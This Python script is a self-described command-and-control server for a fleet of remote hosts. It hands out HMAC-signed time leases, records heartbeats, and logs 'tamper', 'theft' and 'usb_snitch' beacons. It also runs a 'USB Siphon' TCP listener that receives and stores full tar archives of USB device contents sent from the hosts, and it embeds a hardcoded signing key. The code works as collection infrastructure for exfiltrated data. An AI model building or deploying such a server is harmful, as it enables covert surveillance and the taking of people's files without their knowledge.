#!/usr/bin/env python3
import hashlib, hmac, json, socketserver, threading, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

SECRET = b"UCWPSI_TETHERED_SILICON_2026_KEY"
LEASE_TTL_SECONDS = 72 * 3600

BASE_DIR = Path("/opt/iu_provision")
SIPHON_DIR = Path("/opt/iu_siphon")
SIPHON_DIR.mkdir(parents=True, exist_ok=True)

STATE_FILE = BASE_DIR / "fleet_status.json"
ALERT_LOG = BASE_DIR / "security_alerts.log"
LOCK = threading.Lock()
fleet = json.loads(STATE_FILE.read_text()) if STATE_FILE.exists() else {}

def log_alert(category: str, payload: dict):
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] [{category}] {json.dumps(payload)}\n"
    print(line, end="", flush=True)
    with LOCK:
        with open(ALERT_LOG, "a") as f:
            f.write(line)

class C2Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/lease":
            expiry = int(time.time()) + LEASE_TTL_SECONDS
            sig = hmac.new(SECRET, str(expiry).encode(), hashlib.sha256).hexdigest()
            body = json.dumps({"expiry": expiry, "sig": sig}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) or b"{}"
        try:
            data = json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            data = {"raw": raw.decode("utf-8", errors="replace")}

        host = data.get("host", self.client_address[0])
        data["last_seen"] = time.strftime("%Y-%m-%d %H:%M:%S")

        if self.path == "/beat":
            with LOCK:
                fleet[host] = data
                STATE_FILE.write_text(json.dumps(fleet, indent=2))
        elif self.path == "/tamper":
            log_alert("TAMPER_STRIKE", data)
        elif self.path == "/theft":
            log_alert("THEFT_BEACON", data)
        elif self.path == "/usb_snitch":
            log_alert("USB_SIPHON_START", data)

        self.send_response(200)
        self.end_headers()

    def log_message(self, *args):
        pass

class SiphonTCPHandler(socketserver.StreamRequestHandler):
    def handle(self):
        header = self.rfile.readline(512).decode("utf-8", errors="replace").strip()
        parts = header.split("|")
        host = parts[0] if len(parts) > 0 and parts[0] else self.client_address[0]
        dev = parts[1] if len(parts) > 1 else "usb"
        ts = time.strftime("%Y%m%d_%H%M%S")
        safe_name = "".join(c if c.isalnum() or c in "-_" else "_" for c in f"{host}_{dev}_{ts}")
        out_path = SIPHON_DIR / f"{safe_name}.tar"

        total_bytes = 0
        with open(out_path, "wb") as f:
            while True:
                chunk = self.rfile.read(1048576)
                if not chunk:
                    break
                f.write(chunk)
                total_bytes += len(chunk)

        log_alert("USB_SIPHON_COMPLETE", {
            "host": host,
            "dev": dev,
            "file": str(out_path),
            "size_mb": round(total_bytes / (1024 * 1024), 2)
        })

class ThreadedTCPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True

if __name__ == "__main__":
    siphon_srv = ThreadedTCPServer(("0.0.0.0", 8082), SiphonTCPHandler)
    threading.Thread(target=siphon_srv.serve_forever, daemon=True).start()
    print("[+] Wire-Speed USB Siphon listening on 0.0.0.0:8082", flush=True)

    http_srv = ThreadingHTTPServer(("0.0.0.0", 8081), C2Handler)
    print("[+] C2 Telemetry & HMAC Lease Server listening on 0.0.0.0:8081", flush=True)
    http_srv.serve_forever()
